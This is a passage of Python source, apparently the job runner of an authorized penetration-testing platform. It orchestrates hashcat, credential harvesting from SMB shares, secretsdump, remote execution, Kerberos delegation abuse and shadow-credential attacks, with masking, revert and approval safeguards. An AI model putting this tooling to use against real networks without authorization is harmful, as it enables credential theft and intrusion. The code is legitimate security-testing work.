                    if proc := procs.get(job["id"]):
                        kill_process_group(proc)
                    return

        watchdog = asyncio.get_running_loop().create_task(unwatched())
        try:
            for mode, items in cracker.by_mode(req).items():
                hashfile, outfile = workdir / f"hashes-{mode}.txt", workdir / f"cracked-{mode}.txt"
                hashfile.write_text(cracker.hashfile(items), encoding="utf-8", newline="\n")
                outfile.write_text("", encoding="utf-8")
                found = cracker.Outfile(outfile, items, result)
                reading = asyncio.get_running_loop().create_task(_every(_CRACK_POLL_S, found.poll))
                try:
                    out = await _exec(
                        job, cracker.build_argv(req, mode, hashfile=hashfile, outfile=outfile),
                        workdir=workdir, no_timeout=True,
                        on_line=lambda line: cracker.read_status(line, result["live"]))
                finally:
                    reading.cancel()
                if out is None:
                    return  # could not start; _exec said why
                found.poll()  # the last read: whatever was written since the previous one
                result["attempts"].append(cracker.summarize(out, mode, items))
                result["live"] = {}
            # hashcat ran to its end (every hash cracked, or the wordlist exhausted), or it was
            # stopped. Anything else is hashcat refusing to run at all, and its own words say why.
            if job["status"] != "cancelled":
                if result["attempts"][-1]["ended"]:
                    job["status"] = "done"
                else:
                    job.update(status="failed", stderr=job.get("stderr") or cracker.error_text(out))
        finally:
            watchdog.cancel()
            if stopped:
                job["stderr"] = stopped["why"]
            result["closed"] = True  # the core reads the job once more after a stop; this says the read is final

    async def run_resolve(job: dict, workdir: Path, req: resolver.ResolveRequest, lock: dict) -> None:
        """Ask the nameserver for each name, with nmap's list scan: nmap resolves them and sends
        nothing to the hosts. The core reads the addresses into the directory and into the host
        list, so that what was collected can be compared with what was scanned."""
        try:
            out = await _exec(job, resolver.build_argv(req), workdir=workdir)
            if out is None:
                return
            job["resolve"] = resolver.parse_output(out, req.names)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", resolve={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", resolve={}, stderr=job.get("stderr") or f"resolve failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_fileread(job: dict, workdir: Path, req: fileread.FileReadRequest, lock: dict) -> None:
        """Read chosen files off a host's shares, one smbclient.py run each, and take the credential
        candidates out of them HERE, in the job: a file's text exists only in the job's memory (the
        tool prints it, it is parsed at once and dropped), so only the candidates leave the job,
        for the depot. The plan gets counts and file names. Nothing is written to the host, and
        nothing that was read is written to the runner."""
        result = job["fileread"]
        try:
            commands = workdir / "cmds.txt"
            guest = False
            for number, file in enumerate(req.files):
                commands.write_text(file.command(), encoding="utf-8", newline="\n")
                out = await _exec(job, fileread.build_argv(req, file, commands_path=str(commands)),
                                  workdir=workdir)
                if out is None:
                    return
                if number == 0 and job["returncode"] not in (0, None) and fileread._MARKER not in out:
                    # The first run died before it read anything, and said why in its error output:
                    # the login (a traceback from the tool). Later files: a login that worked once
                    # works again, and a run that dies is a file that could not be read.
                    for secret in req.login_secrets() | {s.upper() for s in req.login_secrets()}:
                        job["stderr"] = job["stderr"].replace(secret, fileread.STARS)
                    for secret in (req.password, req.nt_hash, req.aes_key, req.ccache_b64):
                        if secret:
                            job["stderr"] = job["stderr"].replace(secret, fileread.STARS)
                    job.update(status="failed", stderr=job.get("stderr") or "smbclient.py did not run")
                    return
                read = fileread.parse_cat(out, file)
                guest = guest or "guest account" in read["note"]
                row = {"share": file.share, "path": file.path, "status": read["status"], "note": read["note"]}
                result["files"].append(row)
                if read["status"] == "read":
                    found = fileread.secrets_in(read["text"], domain=req.domain, filename=file.path.rsplit("\\", 1)[-1])
                    for record in found:
                        if record["value"].lower() in req.login_secrets():
                            continue  # the login the job came with is not something the files held
                        record["found_on"] = [req.host]
                        record["label"] = f"read from \\\\{file.share}\\{file.path} ({record['meta']['how']})"
                        record["meta"]["file"] = file.where()
                        result["records"].append(record)
            counted: dict[str, int] = {}
            for row in result["files"]:
                counted[row["status"]] = counted.get(row["status"], 0) + 1
            result["counts"] = counted
            result["credentials"] = len(result["records"])
            result["guest"] = guest
            if job["status"] != "cancelled":
                if not counted.get("read"):
                    # Nothing was read: say why the first file was not, in the tool's own words.
                    first = result["files"][0]
                    job.update(status="failed", stderr=(
                        f"none of the {len(req.files)} files could be read ({first['share']}\\{first['path']}: "
                        f"{first['status']}{', ' + first['note'] if first['note'] else ''})"))
                    result["records"] = []
                else:
                    job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", fileread={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", stderr=job.get("stderr") or f"read files failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_keyscan(job: dict, workdir: Path, req: KeyscanRequest, lock: dict) -> None:
        """Read the jump host's public host keys with ssh-keyscan, and send back type, key and
        fingerprint per key. Nothing is written anywhere: the scan sends no credential."""
        result = job["keyscan"]
        try:
            out = await _exec(job, keyscan_argv(req), workdir=workdir)
            if out is None:
                return
            found = parse_keyscan(out, req.host, req.port)
            result["host_keys"] = found
            job["note"] = "" if found else f"ssh-keyscan got no host key from {req.host}:{req.port}"
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", keyscan={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", stderr=job.get("stderr") or f"keyscan failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_snaffle(job: dict, workdir: Path, req: snaffle.SnaffleRequest, lock: dict) -> None:
        """Run Snaffler's classifiers over the shares of the hosts, and split what it wrote in
        two, HERE, in the job: the hit's metadata (host, share, path, triage, rule, size) for the
        plan and the log, and the text around a match for the depot, sealed. Nothing is written to
        the hosts. What the tool downloaded to look at is deleted by the tool or dies with the
        workspace; only the records above leave the job."""
        result = job["snaffle"]
        try:
            out_dir, base = workdir / "out", workdir / "dl"
            users_file = None
            if req.user_names:
                users_file = workdir / "users.txt"       # too many for a command line; the job's own workspace
                snaffle.write_users(users_file, req.user_names)
            rules_dir = None
            if req.rule_files:
                # the operator's own rule files: into the job's workspace too, under their own names
                # (RuleFile refuses a path for one), and read by the classifier from there
                rules_dir = workdir / "rules"
                snaffle.write_rules(rules_dir, req.rule_files)
            hold = str(hold_dir(job["id"])) if req.keep_files else None   # the job's hold: outlives the workspace
            out = await _exec(job, snaffle.build_argv(req, out_dir=str(out_dir), base=str(base), users_file=users_file
                                                      and str(users_file), rules_dir=str(rules_dir) if rules_dir else None,
                                                      hold=hold),
                              workdir=workdir)
            if out is None:
                return
            lines, errors = snaffle.read_results(out_dir)
            found = snaffle.collect(lines, hosts={host.lower() for host in req.hosts},
                                   min_triage=req.min_triage, max_hits=req.max_hits)
            result.update(hits=found["hits"], records=found["records"], counts=found["counts"],
                          total=found["total"], eligible=found["eligible"], truncated=found["truncated"])
            if req.keep_files:
                # The files a rule hit, as the classifier streamed them into the job's hold: said
                # here as metadata only (id, name, size, digest, where from), never a byte, and each
                # one is entered in the hold's bookkeeping under its id, which is what the endpoint
                # serves by. Each hit is told what became of its file. The hold is the core's to
                # empty (release), and goes an hour after the job otherwise.
                rows = snaffle.read_file_rows(out_dir)
                files = snaffle.held_files(Path(hold), rows, count=req.keep_max_files)
                for kept in files:
                    hold_file(job["id"], kept["id"], Path(hold) / kept.pop("kept"), kept["size"], kept["sha256"])
                result.update(files=files, **snaffle.tie_files(found["hits"], rows))
            result["job_id"] = job["id"]       # what the core fetches the files by, and releases by
            if req.file_list:
                # what the walk saw, hit or not: names, sizes and times for the plan (bounded), and
                # a count over every row. The listing file dies with the workspace.
                result["listed"] = snaffle.read_listing(out_dir, hosts={host.lower() for host in req.hosts})
            result["dry_run"] = req.dry_run
            if req.rule_files:
                # whose rules ran: the mode, the files and the rules among them (names, no text)
                result["rules"] = snaffle.rule_summary(req, digests=False)
            result["stats"] = (out or "").strip().splitlines()[-1][:200] if (out or "").strip() else ""
            if job["returncode"] not in (0, None) and not lines:
                # the tool died and said why in its error output; the URL carries the login
                job["stderr"] = _star(job.get("stderr", ""), _logins(req))
                job.update(status="failed", snaffle={}, stderr=job.get("stderr") or "the share classifier did not run")
                return
            if not lines and errors:
                # it ran and wrote no result: a login that was refused says so in the error file
                why = snaffle._clean("; ".join(errors)[:300], 300)
                job.update(status="failed", snaffle={}, stderr=_star(why, _logins(req)) or "the share classifier found nothing and said nothing")
                return
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", snaffle={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", stderr=job.get("stderr") or f"snaffle failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    def _logins(req: snaffle.SnaffleRequest) -> set[str]:
        """Every way the login may be spelled in what the tool prints: as it is, in any letter
        case, and percent-encoded as the connection string carries it."""
        forms = set()
        for value in (req.password, req.nt_hash, req.aes_key):
            if value:
                forms |= {value, value.lower(), value.upper(), quote(value, safe=""), quote(value.lower(), safe="")}
        return forms

    def _star(text: str, secrets: set[str]) -> str:
        for secret in secrets:
            if secret:
                text = text.replace(secret, snaffle.STARS)
        return text

    async def run_pullfile(job: dict, workdir: Path, req: pullfile.PullRequest, lock: dict) -> None:
        """Pull the named files off the hosts' shares into the job's HOLD, and say what became of
        each in the result -- as metadata only (id, size, digest, where from), never a byte. The
        script streams a file a chunk at a time, whole or not at all; a file it holds is entered
        in the hold's bookkeeping here, which is what the endpoint serves by.

        The script is run once a host (its login names one host), each run into a sub-hold of its
        own under the job's hold: the script's ids start again at f1 on every host, so a second
        host's files must never land where the first host's are. The ids on the result are carried
        on over the hosts' (f1, f2, f3...), so each is unique, and the hold's bookkeeping knows
        which file on the disk each one is. A host that could not be logged into, or reached, does not
        fail the others: its files are rows that say why. The job fails when the tool died, or
        when no host could be logged into at all. The hold is the core's to empty (release) and
        goes an hour after the job otherwise; a job that does not end done loses it at once
        (_job_ended). Nothing is written to the hosts."""
        result = job["pullfile"]
        try:
            out_dir, hold = workdir / "out", hold_dir(job["id"])
            rows: list[dict] = []
            number, said, errors = 0, "", []
            for index, host in enumerate(req.login.hosts):
                # the script's login names the host it is run against, and its DNS name for a
                # Kerberos ticket: the same request, for this one host
                one = req.model_copy(update={"login": req.login.model_copy(update={"hosts": [host]})})
                out_one, under = out_dir / ("h%d" % index), hold / ("h%d" % index)
                under.mkdir(parents=True, exist_ok=True)      # the script writes into it, by its own ids
                out = await _exec(job, pullfile.build_argv(req=one, out_dir=str(out_one), hold_dir=str(under)),
                                  workdir=workdir)
                if out is None:
                    return
                said = (out or "").strip().splitlines()[-1][:200] if (out or "").strip() else said
                found = pullfile.read_manifest(out_one)
                if found is None:
                    # the tool died and said why in its error output; the URL carries the login
                    job["stderr"] = _star(job.get("stderr", ""), _logins(req.login))
                    job.update(status="failed", pullfile={}, stderr=job.get("stderr") or "the pull did not write its manifest")
                    return
                if found["error"]:
                    errors.append(found["error"])
                    # the host's files stay on the result, each with why nothing was read from it
                    for target in req.files:
                        share, _, path = target.partition("\\")
                        rows.append({"id": "", "status": "unreadable", "host": host, "share": share, "path": path,
                                     "name": path.rsplit("\\", 1)[-1], "unc": "", "listed": None, "size": None,
                                     "sha256": "", "mime": "", "why": snaffle._clean(found["error"], 300)})
                    continue
                for row in found["files"]:
                    # the script's ids start again at f1 on every host: on the result they carry on
                    old, number = row["id"], number + 1
                    row["id"] = "f%d" % number
                    if row["status"] == pullfile.PULLED:
                        hold_file(job["id"], row["id"], under / old, row["size"], row["sha256"])
                    rows.append(row)
            if errors and len(errors) == len(req.login.hosts):
                job.update(status="failed", pullfile={}, stderr=_star(errors[0], _logins(req.login)))
                return
            pulled = [row for row in rows if row["status"] == pullfile.PULLED]
            # every row stays on the result, taken or refused: a refusal is the tool's own answer
            # (the file is not there, the disk cannot take it: with the numbers) and the plan reads it
            result.update(files=rows, hosts=list(req.login.hosts), pulled=len(pulled),
                          bytes=sum(row["size"] for row in pulled), refused=len(rows) - len(pulled),
                          hosts_not_reached=len(errors), job_id=job["id"], stats=said)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", pullfile={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", stderr=job.get("stderr") or f"pullfile failed: {exc}")
        finally:
            procs.pop(job["id"], None)

    async def run_secretsdump(job: dict, workdir: Path, req: secretsdump.SecretsDumpRequest,
                              lock: dict) -> None:
        """Dump the SAM and LSA secrets of a host. Authenticated with a login that is administrator
        there (masked on the job). NetExec exports the dumps under its state directory and keeps
        every hash in its workspace database; tool_env places both in the job's workspace.
        secretsdump.py reads the hives it saves on the host over SMB and keeps nothing here. The
        records are parsed in memory and go back to the core for the depot, never the log."""
        try:
            run = _exec_nxc if req.backend is secretsdump.Backend.nxc else _exec
            out = await run(job, secretsdump.build_argv(req), workdir=workdir)
            if out is None:
                return
            result = secretsdump.parse_output(out, req)
            errors, records = result.pop("errors"), result["records"]
            if result.get("truncated"):
                errors = [*(errors or []), f"{result['truncated']} records beyond the {secretsdump.MAX_ROWS} "
                                           "kept were not read out of the output"]
            if errors and not records:
                # Nothing was recovered and the tool said why: a refused login, a host that is not
                # there, a host that is not Windows. A failed job with the tool's own reason.
                job.update(status="failed", stderr="; ".join(errors)[-1500:])
                return
            if not records:
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or (
                        "the tool printed no record the parsers read (dumps seen: "
                        + (", ".join(result["sections"]) or "none") + ")"))
                return
            # Recovered. If something failed after that (NTDS on a domain controller, with the
            # impacket backend), what was recovered is kept and the failure travels with it.
            result["warnings"] = errors
            job["secretsdump"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", secretsdump={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", secretsdump={}, stderr=job.get("stderr") or f"secretsdump failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_nopac(job: dict, workdir: Path, req: nopac.NopacRequest, lock: dict) -> None:
        """noPac vulnerability check (nxc -M nopac). Metadata only; no secret recovered."""
        try:
            out = await _exec_nxc(job, nopac.build_argv(req), workdir=workdir)
            if out is None:
                return
            job["nopac"] = nopac.parse_nopac(out)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", nopac={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", nopac={}, stderr=job.get("stderr") or f"nopac check failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_zerologon(job: dict, workdir: Path, req: zerologon.ZerologonRequest, lock: dict) -> None:
        """Zerologon vulnerability check (nxc -M zerologon). Metadata only; no secret recovered."""
        try:
            out = await _exec_nxc(job, zerologon.build_argv(req), workdir=workdir)
            if out is None:
                return
            job["zerologon"] = zerologon.parse_zerologon(out)
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", zerologon={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", zerologon={}, stderr=job.get("stderr") or f"zerologon check failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_remote_exec(job: dict, workdir: Path, req: remote_exec.RemoteExecRequest, lock: dict) -> None:
        """Run one operator-supplied command on a host with recovered creds (psexec/smbexec/wmiexec/
        atexec/dcomexec, or nxc smb/wmi/winrm -x). INTRUSIVE; the core resolved approval, the runner
        holds the DENY floor at the endpoint. The command is ONE argv element (behind a -- terminator)
        or, for smbexec which has no command positional, one stdin line -- never a host-side shell
        string. The command's stdout is DATA (may hold secrets incidentally): it rides the job back to
        the core, which records it as evidence output, and is not forced into the log here."""
        try:
            stdin_text = remote_exec.stdin_payload(req)  # None except smbexec
            argv = remote_exec.build_argv(req)
            out = await (_exec_nxc if argv[0] == "nxc" else _exec)(  # NetExec prints nothing on an unreachable host
                job, argv, workdir=workdir, stdin_text=stdin_text)
            if out is None:
                return
            job["remote_exec"] = remote_exec.parse_exec(out, req)
            if job["remote_exec"]["errors"]:
                # The tool said so itself: the login was refused, the host unreachable, the service
                # not created. That is a failed job with the tool's reason, never a command that ran.
                job.update(status="failed", stderr="; ".join(job["remote_exec"]["errors"])[-1500:])
                return
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", remote_exec={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", remote_exec={}, stderr=job.get("stderr") or f"remote exec failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_delegation(job: dict, workdir: Path, req: delegation.DelegationRequest, lock: dict) -> None:
        """Kerberos delegation. findDelegation (enum/unconstrained) is a read. rbcd is an AD WRITE that
        is reverted in this same job (`-action remove` of exactly our SID). getST (constrained/s4u2self)
        mints a service ticket; the ccache is KEY MATERIAL, so the workdir is tmpfs-preferring and
        SHREDDED, and only the ccache PATH + metadata ride the job back (the core moves/shreds it)."""
        op = req.operation
        script = delegation.BINARY[op]
        rbcd_wrote = False
        result: dict = {"operation": op.value}
        try:
            if op in delegation._READ_OPS:
                out = await _exec(job, [script, *delegation.build_argv(req)], workdir=workdir)
                if out is None:
                    return
                result["delegations"] = delegation.parse_find(out)
                if not result["delegations"] and (why := _tool_failure(out)):
                    # nothing listed AND a failure bullet: the tool could not ask, it was not
                    # answered "none" (it exits 0 on an unreachable DC)
                    if job["status"] != "cancelled":
                        job.update(status="failed", stderr=job.get("stderr") or why)
                    return
            elif op == delegation.Operation.rbcd:
                out = await _exec(job, [script, *delegation.build_argv(req)], workdir=workdir)
                if out is None:
                    return
                w = delegation.parse_rbcd_write(out)
                result.update(wrote=w["wrote"], already=w["already"],
                              delegate_from=w["delegate_from"], delegate_to=w["delegate_to"])
                if not (w["wrote"] or w["already"]):
                    if job["status"] != "cancelled":
                        job.update(status="failed", stderr=job.get("stderr") or (w.get("error") or "rbcd write did not apply"))
                    return
                result["delegate_from"], result["delegate_to"] = req.delegate_from, req.delegate_to
                if req.keep:   # left in place on purpose: a ticket is requested next, rbcd_remove closes it
                    result["change"] = delegation.rbcd_change_record(req)
                    result["change"]["reverted"] = False
                    result["left_open"] = True
                else:
                    rbcd_wrote = True
                    await _delegation_rbcd_revert(job, req, result, workdir)
                    rbcd_wrote = False
                    result["change"] = delegation.rbcd_change_record(req)
                    result["change"]["reverted"] = bool(result.get("reverted"))
            elif op in (delegation.Operation.addspn, delegation.Operation.dnstool):
                out = await _exec(job, [script, *delegation.build_argv(req)], workdir=workdir)
                if out is None:
                    return
                w = delegation.parse_write(out)
                applied = job.get("returncode") == 0 and not w["error"]
                result.update(applied=applied, error=w["error"])
                if not applied:
                    if job["status"] != "cancelled":
                        job.update(status="failed", stderr=job.get("stderr") or (w.get("error") or "the write did not apply"))
                    return
                result["change"] = delegation.write_change_record(req)
                if req.keep:
                    result["change"]["reverted"] = False
                    result["left_open"] = True
                else:
                    rbcd_wrote = True
                    await _delegation_rbcd_revert(job, req, result, workdir)
                    rbcd_wrote = False
                    result["change"]["reverted"] = bool(result.get("reverted"))
            elif op == delegation.Operation.rbcd_remove:
                out = await _exec(job, [script, *delegation.build_argv(req)], workdir=workdir)
                if out is None:
                    return
                r = delegation.parse_rbcd_revert(out)
                result.update(removed=r["reverted"], error=r["error"],
                              delegate_from=req.delegate_from, delegate_to=req.delegate_to)
                if not r["reverted"]:
                    if job["status"] != "cancelled":
                        job.update(status="failed", stderr=job.get("stderr") or (r.get("error") or "rbcd remove did not apply"))
                    return
            else:  # getST: constrained / s4u2self -> a ticket
                out = await _exec(job, [script, *delegation.build_argv(req)], workdir=workdir)
                if out is None:
                    return
                g = delegation.parse_getst(out)
                result.update(success=g["success"], impersonated=g["impersonated"], error=g["error"])
                if op is delegation.Operation.request:
                    # nothing is impersonated: say for which service the ticket is
                    result["spn"] = req.spn or ""
                if g["success"] and g["ccache_path"]:
                    cc = next((p for p in sorted(workdir.rglob("*.ccache"))
                               if p.name == Path(g["ccache_path"]).name), None)
                    if cc and cc.is_file():
                        result["ccache_b64"] = base64.b64encode(cc.read_bytes()).decode("ascii")
                        result["ccache_name"] = cc.name
            job["delegation"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", delegation={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", delegation={}, stderr=job.get("stderr") or f"delegation failed: {exc}")
        finally:
            if rbcd_wrote:  # write applied but revert never ran: close it now, record the manual command
                try:
                    await _delegation_rbcd_revert(job, req, result, workdir)
                except Exception:
                    result["revert_failed"] = True
                if result.get("revert_failed"):
                    result.setdefault("manual_revert",
                                      " ".join([script, *delegation.build_write_revert_argv(req, mask=True)]))
                    job["delegation"] = result
            procs.pop(job["id"], None)
            _shred(workdir)  # the getST ccache is clear on disk
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def _delegation_rbcd_revert(job: dict, req: delegation.DelegationRequest, result: dict,
                                      workdir: Path) -> None:
        """Take back exactly what one writing operation added (rbcd's remove, addspn -r, dnstool
        ldapdelete). A failed revert is LOUD: revert_failed + the exact masked manual command."""
        argv = delegation.build_write_revert_argv(req)
        out = await _exec(job, [delegation.BINARY[req.operation], *argv], workdir=workdir)
        if out is None:
            result["revert_failed"] = True
            result["manual_revert"] = " ".join([delegation.BINARY[req.operation],
                                                 *delegation.build_write_revert_argv(req, mask=True)])
            return
        if req.operation is delegation.Operation.rbcd:
            r = delegation.parse_rbcd_revert(out)
        else:
            w = delegation.parse_write(out)
            r = {"reverted": job.get("returncode") == 0 and not w["error"], "error": w["error"]}
        result["reverted"] = r["reverted"]
        if not r["reverted"]:
            result["revert_failed"] = True
            result["manual_revert"] = " ".join([delegation.BINARY[req.operation],
                                                 *delegation.build_write_revert_argv(req, mask=True)])

    async def run_shadowcred(job: dict, workdir: Path, req: shadowcred.ShadowCredRequest, lock: dict) -> None:
        """Standalone Shadow Credentials: nxc adds a KeyCredentialLink on the target, certipy auth turns
        the PFX into the target's NT hash + a TGT (UnPAC-the-hash), then nxc removes exactly the key we
        added. AD WRITE, reverted in this one job. The PFX and the TGT ccache are clear on disk, so the
        workdir is tmpfs-preferring and SHREDDED; the PFX (base64) and NT hash ride the job back for the
        depot. A failed revert is LOUD (revert_failed + the exact DeviceID-keyed manual command)."""
        result: dict = {"added": False, "device_id": None, "target": None, "minted": False,
                        "authenticated": False, "pfx_b64": None, "pfx_name": None, "nt_hash": None,
                        "lm_hash": None, "upn": None, "reverted": False, "revert_failed": False,
                        "revert_detail": "", "manual_revert": None, "change": {}}
        device_id = None
        added = False
        try:
            add_out = await _exec(job, shadowcred.build_add_argv(req), workdir=workdir)
            if add_out is None:
                return
            a = shadowcred.parse_add(add_out)
            if not a["ok"] or not a.get("device_id"):
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or "the shadow credential was not added")
                return
            device_id = a["device_id"]
            added = True
            result.update(added=True, device_id=device_id, target=a.get("target"))
            pfxs = sorted(workdir.rglob("*.pfx"))
            declared = a.get("pfx_path")
            pfx_file = next((p for p in pfxs if declared and p.name == Path(declared).name),
                            pfxs[-1] if pfxs else None)
            if pfx_file and pfx_file.is_file():
                result.update(pfx_b64=base64.b64encode(pfx_file.read_bytes()).decode("ascii"),
                              pfx_name=pfx_file.name, minted=True)
                if req.authenticate:
                    auth_out = await _exec(job, shadowcred.build_auth_argv(req, pfx_path=str(pfx_file)),
                                           workdir=workdir)
                    if auth_out is not None:
                        au = shadowcred.parse_auth(auth_out)
                        result.update(nt_hash=au["nt_hash"], lm_hash=au["lm_hash"], upn=au["upn"],
                                      authenticated=bool(au["nt_hash"]))
            await _shadowcred_teardown(job, req, result, device_id, workdir)
            added = False
            result["change"] = shadowcred.change_record(req, device_id=device_id,
                                                        reverted=bool(result.get("reverted")))
            job["shadowcred"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", shadowcred={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", shadowcred={}, stderr=job.get("stderr") or f"shadow credentials failed: {exc}")
        finally:
            if added and device_id:  # added but revert never ran: close it now
                try:
                    await _shadowcred_teardown(job, req, result, device_id, workdir)
                except Exception:
                    result["revert_failed"] = True
                if result.get("revert_failed"):
                    result.setdefault("manual_revert",
                                      shadowcred.manual_revert_command(req, device_id=device_id))
                    job["shadowcred"] = result
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def _shadowcred_teardown(job: dict, req: shadowcred.ShadowCredRequest, result: dict,
                                   device_id: str, workdir: Path) -> None:
        """Remove exactly the KeyCredential DeviceID we added. Loud on failure."""
        out = await _exec(job, shadowcred.build_remove_argv(req, device_id=device_id), workdir=workdir)
        if out is None:
            result["revert_failed"] = True
            result["manual_revert"] = shadowcred.manual_revert_command(req, device_id=device_id)
            return
        r = shadowcred.parse_remove(out)
        result["reverted"], result["revert_detail"] = r["ok"], "key credential removed" if r["ok"] else ""
        if not r["ok"]:
            result["revert_failed"] = True
            result["manual_revert"] = shadowcred.manual_revert_command(req, device_id=device_id)

    async def run_nxc_reads(job: dict, workdir: Path, req: nxc_reads.NxcReadRequest, lock: dict) -> None:
        """One read-only NetExec module (pre2k over LDAP, webdav or timeroast over SMB). What it
        recovers -- a pre-created computer account's confirmed password, the tickets pre2k saves
        under its state directory (the job's workspace), the SNTP-MS hashes of timeroast -- are
        SECRETS: parsed in memory here for the core to put in the depot, and written nowhere else by
        the runner. The workspace is shredded when the job ends."""
        try:
            out = await _exec_nxc(job, nxc_reads.build_argv(req), workdir=workdir)
            if out is None:
                return
            parsed = nxc_reads.parse_nxc_read(req.module, out)
            if req.module is nxc_reads.ReadModule.pre2k:
                parsed["secrets"].extend(nxc_reads.collect_pre2k_tickets(workdir))
            if job["status"] != "cancelled" and (why := parsed.get("metadata", {}).get("error")):
                # the module's own failure bullet: it could not ask, and said so (exiting 0)
                job.update(status="failed", stderr=job.get("stderr") or str(why))
                return
            if job["status"] != "cancelled" and req.module is nxc_reads.ReadModule.reach \
                    and parsed.get("metadata", {}).get("reachable") is None:
                job.update(status="failed", stderr=job.get("stderr") or "the host said neither that it could "
                           "reach the address nor that it could not")
                return
            job["nxc_reads"] = parsed
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", nxc_reads={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", nxc_reads={}, stderr=job.get("stderr") or f"nxc reads failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_gettgt(job: dict, workdir: Path, req: gettgt.GetTgtRequest, lock: dict) -> None:
        """Ask for a ticket-granting ticket with getTGT.py. The tool writes the credential cache into
        the job's workspace; it is KEY MATERIAL, read here in memory for the core to put in the depot,
        and the workspace is shredded when the job ends. The run is judged by whether a cache was
        written, not by the exit code: the tool exits 0 on a refusal too."""
        try:
            out = await _exec(job, [gettgt.BINARY, *gettgt.build_argv(req)], workdir=workdir)
            if out is None:
                return
            got = gettgt.parse_gettgt(out)
            result: dict = {"saved": got["saved"], "ccache_name": got["ccache_name"], "error": got["error"]}
            cc = next(iter(sorted(workdir.glob("*.ccache"))), None)
            if got["saved"] and cc is not None and cc.is_file():
                result["ccache_b64"] = base64.b64encode(cc.read_bytes()).decode("ascii")
                result["ccache_name"] = cc.name
            else:
                result["saved"] = False
                if job["status"] != "cancelled":
                    job.update(status="failed", stderr=job.get("stderr") or got["error"]
                               or "no ticket was saved")
                return
            job["gettgt"] = result
            if job["status"] != "cancelled":
                job["status"] = "done"
            after = await gate()
            if job["status"] == "done" and (broke := _egress_broke(lock, after)):
                job.update(status="failed", gettgt={}, stderr=broke + "Result discarded; run it again.")
        except Exception as exc:
            job.update(status="failed", gettgt={}, stderr=job.get("stderr") or f"ticket request failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_cert_auth(job: dict, workdir: Path, req: certlogin.CertLoginRequest,
                             lock: dict) -> None:
        """Authenticate with a certificate. The certificate is written into the job's workspace as a
        file (certipy takes a path), the workspace is shredded when the job ends, and what the run
        recovers -- the NT hash and the ticket-granting ticket -- rides the job back for the depot,
